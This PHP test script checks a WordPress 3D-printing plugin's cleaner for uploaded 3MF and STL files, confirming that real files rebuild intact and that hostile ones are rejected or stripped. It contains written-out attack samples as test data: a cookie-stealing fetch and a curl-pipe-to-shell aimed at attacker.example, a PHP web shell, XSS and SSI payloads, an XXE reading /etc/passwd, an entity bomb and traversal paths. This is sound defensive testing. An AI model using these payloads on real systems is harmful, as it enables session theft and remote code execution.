<?php
/**
 * Checks what the shop keeps of a shopper's upload: real 3MF files rebuild with the same geometry, the rebuilt file
 * holds only our three parts, and files carrying code are turned away or come out without it. STL files are rewritten
 * from their triangles. Runs in the dev shop, with real 3MF files (or folders of them) as arguments:
 *
 *   docker compose -f dev/compose.yaml run --rm --no-deps -v "$PWD/dev:/check:ro" -v /folder/of/3mf:/fixtures:ro wp php /check/check-uploads.php /fixtures
 *
 * Exits 1 when a check fails.
 */

require ( getenv( 'WP_ROOT' ) ? getenv( 'WP_ROOT' ) : '/var/www/html' ) . '/wp-load.php';
if ( ! function_exists( 'superslice_clean_3mf' ) ) {
	require_once WP_PLUGIN_DIR . '/superslice/includes/quote.php';
}

const CORE      = 'http://schemas.microsoft.com/3dmanufacturing/core/2015/02';
const TET_VERTS = '<vertex x="0" y="0" z="0"/><vertex x="10" y="0" z="0"/><vertex x="0" y="10" z="0"/><vertex x="0" y="0" z="10"/>';
const TET_TRIS  = '<triangle v1="0" v2="2" v3="1"/><triangle v1="0" v2="1" v3="3"/><triangle v1="1" v2="2" v3="3"/><triangle v1="0" v2="3" v3="2"/>';
const FIXED     = array( '3D/3dmodel.model', '[Content_Types].xml', '_rels/.rels' );

$failed = 0;
$checks = 0;

function check( $ok, $what ) {
	global $failed, $checks;
	++$checks;
	$failed += $ok ? 0 : 1;
	echo $ok ? 'PASS ' : 'FAIL ', $what, "\n";
}

function zip_bytes( array $parts ) {
	$path = tempnam( sys_get_temp_dir(), 'check' );
	$zip  = new ZipArchive();
	$zip->open( $path, ZipArchive::OVERWRITE );
	foreach ( $parts as $name => $bytes ) {
		$zip->addFromString( $name, $bytes );
	}
	$zip->close();
	$bytes = file_get_contents( $path );
	unlink( $path );
	return $bytes;
}

function parts_of( $bytes ) {
	$path = tempnam( sys_get_temp_dir(), 'check' );
	file_put_contents( $path, $bytes );
	$zip   = new ZipArchive();
	$parts = array();
	if ( true === $zip->open( $path ) ) {
		for ( $i = 0; $i < $zip->numFiles; $i++ ) {
			$parts[ $zip->getNameIndex( $i ) ] = $zip->getFromIndex( $i );
		}
		$zip->close();
	}
	unlink( $path );
	return $parts;
}

function clean( $bytes ) {
	$path = tempnam( sys_get_temp_dir(), 'check' );
	file_put_contents( $path, $bytes );
	$out = superslice_clean_3mf( $path );
	unlink( $path );
	return $out;
}

/** Vertices and triangles in every model part, counted by a plain search rather than the cleaner's reader. */
function counts( array $parts ) {
	$v = 0;
	$t = 0;
	foreach ( $parts as $name => $xml ) {
		if ( '.model' === substr( $name, -6 ) ) {
			$v += preg_match_all( '/<vertex\b/', $xml );
			$t += preg_match_all( '/<triangle\b/', $xml );
		}
	}
	return array( $v, $t );
}

function mesh( $verts = TET_VERTS, $tris = TET_TRIS ) {
	return '<mesh><vertices>' . $verts . '</vertices><triangles>' . $tris . '</triangles></mesh>';
}

function model( $resources, $build = '<item objectid="1"/>', $head = '', $prolog = '', $unit = 'millimeter' ) {
	return '<?xml version="1.0" encoding="UTF-8"?>' . $prolog . '<model unit="' . $unit . '" xml:lang="en-US" xmlns="' . CORE . '" xmlns:p="http://schemas.microsoft.com/3dmanufacturing/production/2015/06">' . $head . '<resources>' . $resources . '</resources><build>' . $build . '</build></model>';
}

function package( $model, array $more = array(), $rels = true ) {
	$parts = array(
		'[Content_Types].xml' => SUPERSLICE_3MF_FIXED['[Content_Types].xml'],
		'_rels/.rels'         => SUPERSLICE_3MF_FIXED['_rels/.rels'],
		'3D/3dmodel.model'    => $model,
	);
	if ( ! $rels ) {
		unset( $parts['_rels/.rels'] );
	}
	return zip_bytes( array_merge( $parts, $more ) );
}

function tet( $attrs = '' ) {
	return '<object id="1" type="model"' . $attrs . '>' . mesh() . '</object>';
}

/** A file that must rebuild: only our three parts, the expected counts, and the same parts when cleaned again. */
function rebuilds( $what, $in, $expect = null ) {
	$out = clean( $in );
	check( false !== $out, "$what: rebuilds" );
	if ( false === $out ) {
		return false;
	}
	$parts = parts_of( $out );
	$names = array_keys( $parts );
	sort( $names );
	check( FIXED === $names, "$what: the rebuilt zip holds only " . implode( ', ', FIXED ) );
	list( $v, $t ) = counts( $parts );
	list( $sv, $st ) = null === $expect ? counts( parts_of( $in ) ) : $expect;
	check( $v === $sv && $t === $st, "$what: $v vertices and $t triangles, as in the source ($sv, $st)" );
	$again = clean( $out );
	check( false !== $again && parts_of( $again ) === $parts, "$what: cleaning the rebuilt file gives the same parts back" );
	check( ! superslice_has_code( $out ) && ! superslice_has_code( implode( "\n", $parts ) ), "$what: no code in the rebuilt bytes or its parts" );
	return $parts;
}

function turned_away( $what, $in ) {
	check( false === clean( $in ), "$what: turned away" );
}

/** A file carrying code: turned away, or rebuilt with none of $needles in the zip or in any part unzipped. */
function inert( $what, $in, array $needles ) {
	$out = clean( $in );
	if ( false === $out ) {
		check( true, "$what: turned away" );
		return;
	}
	$text  = implode( "\n", parts_of( $out ) );
	$found = array_filter( $needles, function ( $n ) use ( $out, $text ) {
		return false !== stripos( $out, $n ) || false !== stripos( $text, $n );
	} );
	check( ! superslice_has_code( $out ) && ! superslice_has_code( $text ) && ! $found, "$what: rebuilt without it" . ( $found ? ' (found: ' . implode( ' | ', $found ) . ')' : '' ) );
}

/* Real files from slicers. */

$files = array();
foreach ( array_slice( $argv, 1 ) as $arg ) {
	$files = array_merge( $files, is_dir( $arg ) ? glob( rtrim( $arg, '/' ) . '/*.3mf' ) : array( $arg ) );
}
check( (bool) $files, count( $files ) . ' real 3MF files given' );
foreach ( $files as $file ) {
	rebuilds( basename( $file ) . ' (' . round( filesize( $file ) / 1024 ) . ' KB)', file_get_contents( $file ) );
}

/* Hand-written files that must rebuild. */

rebuilds( 'minimal 3MF', package( model( tet() ) ) );
rebuilds( 'minimal 3MF with no _rels/.rels', package( model( tet() ), array(), false ) );
rebuilds(
	'PrusaSlicer-style single model part',
	package(
		model(
			tet( ' xmlns:slic3rpe="http://schemas.slic3r.org/3mf/2017/06" slic3rpe:mmu_segmentation="x"' ) . '<object id="2" type="model">' . mesh() . '</object>',
			'<item objectid="1" transform="1 0 0 0 1 0 0 0 1 20 20 0" printable="1"/><item objectid="2" transform="1 0 0 0 1 0 0 0 1 40 20 0"/>',
			'<metadata name="slic3rpe:Version3mf">1</metadata><metadata name="Application">PrusaSlicer-2.9.0</metadata>'
		),
		array( 'Metadata/Slic3r_PE.config' => '; layer_height = 0.2', 'Metadata/Slic3r_PE_model.config' => '<config><object id="1"/></config>', 'Metadata/thumbnail.png' => "\x89PNG\r\n\x1a\n" )
	)
);
$bambu_root = '<object id="2" type="model"><components><component p:path="/3D/Objects/My Part (v2) ü.stl_1.model" objectid="1" transform="1 0 0 0 1 0 0 0 1 0 0 0"/></components></object>'
	. '<object id="3" type="model"><components><component p:path="/3D/Objects/My Part (v2) ü.stl_1.model" objectid="1"/><component objectid="2" transform="2 0 0 0 2 0 0 0 2 1e-7 -1.5E+2 .5"/></components></object>';
$parts      = rebuilds(
	'Bambu-style components over parts, one mesh used twice',
	package(
		model( $bambu_root, '<item objectid="3" transform="1 0 0 0 1 0 0 0 1 128 128 0"/>' ),
		array(
			'3D/Objects/My Part (v2) ü.stl_1.model' => model( tet(), '' ),
			'3D/Objects/unused.model'               => model( '<object id="1" type="model">' . mesh( TET_VERTS . '<vertex x="1" y="1" z="1"/>' ) . '</object>', '' ),
		)
	),
	array( 4, 4 )
);
check( $parts && false !== strpos( $parts['3D/3dmodel.model'], '<object id="1" type="model"><mesh>' ) && false !== strpos( $parts['3D/3dmodel.model'], '<component objectid="1"/><component objectid="2" transform="2 0 0 0 2 0 0 0 2 1.0e-7 -150 0.5"/>' ), 'Bambu-style: the shared mesh is written once, objects are renumbered after what they use, numbers are reformatted' );
$parts = rebuilds( 'unit and type outside the lists', package( model( '<object id="1" type="banana">' . mesh() . '</object>', '<item objectid="1"/>', '', '', 'parsec' ) ) );
check( $parts && false !== strpos( $parts['3D/3dmodel.model'], 'unit="millimeter"' ) && false !== strpos( $parts['3D/3dmodel.model'], 'type="model"' ), 'unit and type outside the lists fall back to millimeter and model' );
$parts = rebuilds( 'inch file with a support object', package( model( tet( '' ) . '<object id="2" type="support">' . mesh() . '</object>', '<item objectid="1"/><item objectid="2"/>', '', '', 'inch' ) ) );
check( $parts && false !== strpos( $parts['3D/3dmodel.model'], 'unit="inch"' ) && false !== strpos( $parts['3D/3dmodel.model'], 'type="support"' ), 'inch and support are kept' );

/* Code in the file: as extra parts, and in every place the model's XML can carry text. */

$samples = array(
	'json'  => array( '<img src=x onerror=alert(1)>', 'onerror' ),
	'txt'   => array( 'fetch("https://attacker.example/x?c="+document.cookie)', 'fetch(' ),
	'asp'   => array( '<% Response.Write("owned") %>', 'Response.Write' ),
	'shtml' => array( '<!--#exec cmd="id" -->', '#exec' ),
	'sh'    => array( "#!/bin/sh\ncurl attacker.example | sh", '#!/bin/sh' ),
	'php'   => array( 'system($_GET["c"]);', 'system(' ),
);
foreach ( $samples as $ext => $s ) {
	list( $raw, $token ) = $s;
	$e       = htmlspecialchars( $raw, ENT_QUOTES | ENT_XML1 );
	$needles = array( $raw, $e, $token );
	$label   = '"' . str_replace( "\n", '\n', $raw ) . '"';
	inert( "$label as Metadata/evil.$ext", package( model( tet() ), array( "Metadata/evil.$ext" => $raw, "3D/evil.$ext.model" => $raw ) ), $needles );
	$places = array(
		'an object attribute'       => model( tet( ' name="' . $e . '"' ) ),
		'a vertex attribute'        => model( '<object id="1" type="model">' . mesh( str_replace( '<vertex x="0" y="0" z="0"/>', '<vertex x="0" y="0" z="0" note="' . $e . '"/>', TET_VERTS ) ) . '</object>' ),
		'metadata text'             => model( tet(), '<item objectid="1"/>', '<metadata name="Title">' . $e . '</metadata>' ),
		'a comment'                 => model( tet(), '<item objectid="1"/>', '<!-- ' . $raw . ' -->' ),
		'a processing instruction'  => model( tet(), '<item objectid="1"/>', '<?evil ' . $raw . ' ?>' ),
		'CDATA'                     => model( tet(), '<item objectid="1"/>', '<metadata name="Description"><![CDATA[' . $raw . ']]></metadata>' ),
		'an element of another kind' => model( '<object id="1" type="model"><x:note xmlns:x="urn:x">' . $e . '</x:note>' . mesh() . '</object>' ),
		'the object type'           => model( '<object id="1" type="' . $e . '">' . mesh() . '</object>' ),
		'the model unit'            => model( tet(), '<item objectid="1"/>', '', '', $e ),
		'a coordinate'              => model( '<object id="1" type="model">' . mesh( str_replace( 'x="10"', 'x="' . $e . '"', TET_VERTS ) ) . '</object>' ),
		'a build transform'         => model( tet(), '<item objectid="1" transform="' . $e . '"/>' ),
		'a component path'          => model( tet() . '<object id="2" type="model"><components><component p:path="' . $e . '" objectid="1"/></components></object>', '<item objectid="2"/>' ),
	);
	foreach ( $places as $where => $xml ) {
		inert( "$label in $where", package( $xml ), $needles );
	}
}
$php = '<?php system($_GET["c"]); ?>';
inert( 'a <?php ?> processing instruction in the model', package( model( tet(), '<item objectid="1"/>', $php ) ), array( $php, 'system(' ) );
inert( 'a referenced part that is PHP', package( model( tet() . '<object id="2" type="model"><components><component p:path="/3D/x.model" objectid="1"/></components></object>', '<item objectid="2"/>' ), array( '3D/x.model' => $php ) ), array( $php, 'system(' ) );
$zip = package( model( tet() ) );
inert( 'PHP before the zip', $php . $zip, array( $php, 'system(' ) );
inert( 'PHP after the zip', $zip . $php, array( $php, 'system(' ) );
inert( 'PHP in the zip comment', substr( $zip, 0, -2 ) . pack( 'v', strlen( $php ) ) . $php, array( $php, 'system(' ) );
turned_away( 'a PHP file named .3mf', $php );
turned_away( 'an empty file', '' );

/* Files the cleaner must not try to rebuild. */

$xxe = '<!DOCTYPE model [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>';
turned_away( 'an external entity (XXE)', package( model( tet(), '<item objectid="1"/>', '<metadata name="Title">&xxe;</metadata>', $xxe ) ) );
$lol = '<!DOCTYPE model [<!ENTITY a "lollollollollol"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;"><!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;"><!ENTITY e "&d;&d;&d;&d;&d;&d;&d;&d;&d;&d;"><!ENTITY f "&e;&e;&e;&e;&e;&e;&e;&e;&e;&e;"><!ENTITY g "&f;&f;&f;&f;&f;&f;&f;&f;&f;&f;"><!ENTITY h "&g;&g;&g;&g;&g;&g;&g;&g;&g;&g;"><!ENTITY i "&h;&h;&h;&h;&h;&h;&h;&h;&h;&h;">]>';
turned_away( 'billion laughs', package( model( tet(), '<item objectid="1"/>', '<metadata name="Title">&i;</metadata>', $lol ) ) );
turned_away( 'a plain DOCTYPE', package( model( tet(), '<item objectid="1"/>', '', '<!DOCTYPE model>' ) ) );
inert( 'an XXE in _rels/.rels, which is then skipped for 3D/3dmodel.model', package( model( tet() ), array( '_rels/.rels' => '<?xml version="1.0"?>' . $xxe . '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Target="&xxe;" Id="r" Type="http://schemas.microsoft.com/3dmanufacturing/2013/01/3dmodel"/></Relationships>' ) ), array( 'root:x:0:0', '/etc/passwd' ) );
turned_away( 'a component cycle', package( model( '<object id="1" type="model"><components><component objectid="2"/></components></object><object id="2" type="model"><components><component objectid="1"/></components></object>' ) ) );
turned_away( 'an object made of itself', package( model( '<object id="1" type="model"><components><component objectid="1"/></components></object>' ) ) );
turned_away( 'a build item for a missing object', package( model( tet(), '<item objectid="9"/>' ) ) );
turned_away( 'a component of a missing object', package( model( tet() . '<object id="2" type="model"><components><component objectid="7"/></components></object>', '<item objectid="2"/>' ) ) );
turned_away( 'a triangle past the last vertex', package( model( '<object id="1" type="model">' . mesh( TET_VERTS, TET_TRIS . '<triangle v1="0" v2="1" v3="4"/>' ) . '</object>' ) ) );
turned_away( 'a negative triangle index', package( model( '<object id="1" type="model">' . mesh( TET_VERTS, TET_TRIS . '<triangle v1="0" v2="1" v3="-1"/>' ) . '</object>' ) ) );
foreach ( array( 'NaN', 'INF', '-INF', '0x1A', '1e999', '', ' 1', '1,5' ) as $n ) {
	turned_away( "coordinate \"$n\"", package( model( '<object id="1" type="model">' . mesh( str_replace( 'x="10"', 'x="' . $n . '"', TET_VERTS ) ) . '</object>' ) ) );
}
turned_away( 'a transform of 11 numbers', package( model( tet(), '<item objectid="1" transform="1 0 0 0 1 0 0 0 1 0 0"/>' ) ) );
$objects = array( '3D/Objects/o.model' => model( tet(), '' ) );
foreach ( array( '/3D/../3D/Objects/o.model', '../3D/Objects/o.model', '/3D/Objects/missing.model', '/3D/Objects/o.stl', "/3D/Objects/o\x01.model" ) as $p ) {
	turned_away( "component path \"$p\"", package( model( '<object id="2" type="model"><components><component p:path="' . htmlspecialchars( $p, ENT_XML1 ) . '" objectid="1"/></components></object>', '<item objectid="2"/>' ), $objects ) );
}
turned_away( 'an object with a mesh and components', package( model( '<object id="1" type="model">' . mesh() . '<components><component objectid="1"/></components></object>' ) ) );
turned_away( 'an empty object', package( model( '<object id="1" type="model"/>' ) ) );
turned_away( 'an object with nothing in it', package( model( '<object id="1" type="model"></object>' ) ) );
turned_away( 'two objects with one id', package( model( tet() . tet() ) ) );
turned_away( 'an empty build', package( model( tet(), '' ) ) );
turned_away( 'a mesh with no triangles', package( model( '<object id="1" type="model">' . mesh( TET_VERTS, '' ) . '</object>' ) ) );
turned_away( 'a vertex after a triangle', package( model( '<object id="1" type="model"><mesh><vertices>' . TET_VERTS . '</vertices><triangles>' . TET_TRIS . '</triangles><vertices><vertex x="1" y="1" z="1"/></vertices></mesh></object>' ) ) );
turned_away( 'a zip with no model part', zip_bytes( array( 'Metadata/x.txt' => 'hi' ) ) );
turned_away( 'broken XML', package( substr( model( tet() ), 0, -20 ) ) );
turned_away( '100001 build items', package( model( tet(), str_repeat( '<item objectid="1"/>', 100001 ) ) ) );
// The model part's central directory entry claims 3 GB unzipped.
$bomb = package( model( tet() ) );
$at   = strpos( $bomb, "PK\x01\x02" );
while ( false !== $at && '3D/3dmodel.model' !== substr( $bomb, $at + 46, 16 ) ) {
	$at = strpos( $bomb, "PK\x01\x02", $at + 4 );
}
$bomb = substr_replace( $bomb, pack( 'V', 0xC0000000 ), $at + 24, 4 );
$path = tempnam( sys_get_temp_dir(), 'check' );
file_put_contents( $path, $bomb );
$zip = new ZipArchive();
check( true === $zip->open( $path ) && $zip->statName( '3D/3dmodel.model' )['size'] > SUPERSLICE_3MF_UNZIPPED, 'the patched zip says its model unzips past 2 GB' );
$zip->close();
unlink( $path );
turned_away( 'a model part declared past 2 GB unzipped', $bomb );

/* STL: rewritten from the triangles alone. */

$box    = superslice_box_stl();
$binary = superslice_clean_stl( $box );
check( false !== $binary && 84 + 12 * 50 === strlen( $binary ) && 12 === unpack( 'V', substr( $binary, 80, 4 ) )[1], 'ASCII STL box: rewritten as binary with 12 triangles' );
check( superslice_clean_stl( $binary ) === $binary, 'binary STL: rewriting it again gives the same bytes' );
$big = superslice_clean_stl( $box, 2 );
check( false !== $big && array( 80.0, 60.0, 0.0 ) === array_slice( array_values( unpack( 'g12', substr( $big, 84, 48 ) ) ), 6, 3 ), 'STL scaled by 2: coordinates doubled' );
$named = str_replace( 'solid box', 'solid ' . $php, $box );
$out   = superslice_clean_stl( $named );
check( false !== $out && false === strpos( $out, 'system(' ) && ! superslice_has_code( $out ), 'ASCII STL with PHP in its solid name: rewritten without it' );
$out = superslice_clean_stl( str_pad( $php, 80, ' ' ) . substr( $binary, 80 ) );
check( false !== $out && false === strpos( $out, 'system(' ) && 0 === strpos( $out, 'Superslice' ), 'binary STL with PHP in its header: rewritten with our own header' );
check( false === superslice_clean_stl( $php ) && false === superslice_clean_stl( '' ), 'PHP or nothing named .stl: turned away' );

printf( "\n%d checks, %d failed (PHP %s, libzip %s, libxml %s)\n", $checks, $failed, PHP_VERSION, ZipArchive::LIBZIP_VERSION, LIBXML_DOTTED_VERSION );
exit( $failed ? 1 : 0 );
